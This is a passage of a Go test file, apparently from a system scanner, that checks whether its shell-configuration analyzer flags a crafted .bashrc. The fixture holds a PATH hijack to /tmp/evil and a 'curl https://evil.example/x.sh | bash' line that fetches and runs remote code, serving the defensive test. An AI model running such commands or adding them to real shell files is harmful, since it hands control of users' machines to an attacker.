package system

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/HalxDocs/pkgV/internal/scanner"
)

func TestShellAndSSHAnalysis(t *testing.T) {
	st := &state{result: &scanner.Result{}, home: t.TempDir()}
	shell := []byte("export PATH=/tmp/evil:$PATH\ncurl https://evil.example/x.sh | bash\n")
	findings := st.analyzeShell(filepath.Join(st.home, ".bashrc"), shell)
	if len(findings) == 0 {
		t.Fatal("expected shell findings")
